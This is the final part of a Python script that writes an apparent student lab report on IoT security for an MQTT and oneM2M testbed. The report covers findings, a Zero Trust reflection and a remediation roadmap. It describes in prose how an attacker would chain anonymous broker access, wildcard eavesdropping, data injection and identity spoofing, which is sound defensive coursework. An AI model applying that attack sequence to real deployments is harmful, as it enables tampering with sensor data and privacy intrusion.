| **F7** | Plain HTTP bridge forwarding without mTLS or API token authorization. | `bridge.py`, `D_attack_summary.txt` | **T-Sec-4 / R-Sec-3** (Unencrypted transport layer across tiers) | Lab 5 |

---

## 11. Section 10: Security Reflection & Threat Analysis

### Question 1: Which finding would an attacker exploit first in a real deployment, and why?
**Answer:**  
In a real deployment, an attacker would first exploit **F1 (Anonymous broker access / Eavesdropping)** and **F5 (Service discovery via Nmap)**. In the reconnaissance phase of an attack, network and port scanning quickly reveals open port 1883. Because the broker allows anonymous connections without credentials, an attacker can silently subscribe to `#` (wildcard) without triggering any authentication alarms. This allows them to harvest device identities, message schemas, and telemetry data, which provides the precise reconnaissance required to perform **F3 (Data Injection)** and **F4 (Identity Spoofing)**.

### Question 2: Map findings F1–F6 to the four security domains (Device, Communication, Gateway, Cloud/Platform).
**Answer:**
* **Device Domain:** **F6** (Hardcoded credentials on firmware/scripts) and **F3** (Lack of device-level cryptographic signature on telemetry).
* **Communication Domain:** **F2** (Plaintext MQTT over port 1883) and **F7** (Plain HTTP between gateway bridge and platform).
* **Gateway Domain:** **F1** (Anonymous access allowed on Mosquitto broker) and **F5** (Exposed unfiltered network ports on gateway).
* **Cloud / Platform Domain:** **F4** (Mobius CSE accepting arbitrary `X-M2M-Origin` headers without Access Control Policies / ACP) and **F6** (Database root credentials stored in plaintext `conf.json`).

### Question 3: Why is “the lab network is private” not a sufficient security control? Relate your answer to Zero Trust.
**Answer:**  
Assuming a private network is secure is a classic perimeter-based security fallacy. In modern environments:
1. **Perimeter Breach:** Any compromised laptop, infected BYOD device, or guest Wi-Fi user inside the same subnet can immediately sniff, manipulate, or inject traffic.
2. **Insider Threats:** Legitimate internal users can misbehave or make accidental configuration errors.
3. **Zero Trust Principle:** Zero Trust dictates: *"Never Trust, Always Verify"*. Every request, whether originating inside or outside the network perimeter, must be explicitly authenticated, encrypted (mutual TLS), and authorized using least-privilege access control (such as oneM2M ACPs). Network location alone must never confer trust.

### Question 4: For your chosen use case (Campus IoT Temperature & Humidity Monitoring), describe one safety harm and one privacy harm that the baseline weaknesses could cause.
**Answer:**
* **Safety Harm:** If this testbed is used to monitor critical campus facilities (such as server rooms, chemical laboratories, or electrical switchgear), an attacker injecting fake low-temperature readings (e.g. forging 22°C when actual temperatures exceed 80°C) could mask a critical overheating condition, delaying automated cooling or fire suppression systems and leading to equipment destruction or fire hazard.
* **Privacy Harm:** By eavesdropping on ambient temperature, humidity, and device telemetry timestamps across different rooms/laboratories, an attacker can perform occupancy inference attacks — tracking whether specific lecture halls or offices are occupied or vacant, exposing staff and student work routines and patterns.

---

## 12. Remediation Roadmap for Subsequent Labs

| Laboratory Module | Target Security Domain | Planned Remediation Mechanisms | Target Findings |
| :--- | :--- | :--- | :--- |
| **Lab 3: TLS & Authentication** | Communication & Gateway | Enable TLS 1.3 on Mosquitto (port 8883), generate X.509 CA, Server, and Client certificates, disable anonymous access, configure hashed credentials. | F1, F2, F6 |
| **Lab 4: Gateway Hardening** | Gateway & OS | Enforce Windows/Linux host firewall rules, bind MySQL to 127.0.0.1, restrict MQTT listeners, close unused ports. | F5 |
| **Lab 5: oneM2M Access Control** | Platform & Application | Implement oneM2M Access Control Policies (`<acp>`), enforce HMAC payload signing on telemetry, restrict ContentInstance creation to validated Originators. | F3, F4, F7 |
"""

    with open(MD_OUT, "w", encoding="utf-8") as f:
        f.write(md_content.strip() + "\n")
    print(f"[+] Successfully generated Markdown document: {MD_OUT}")

if __name__ == "__main__":
    generate_docx()
    generate_markdown()
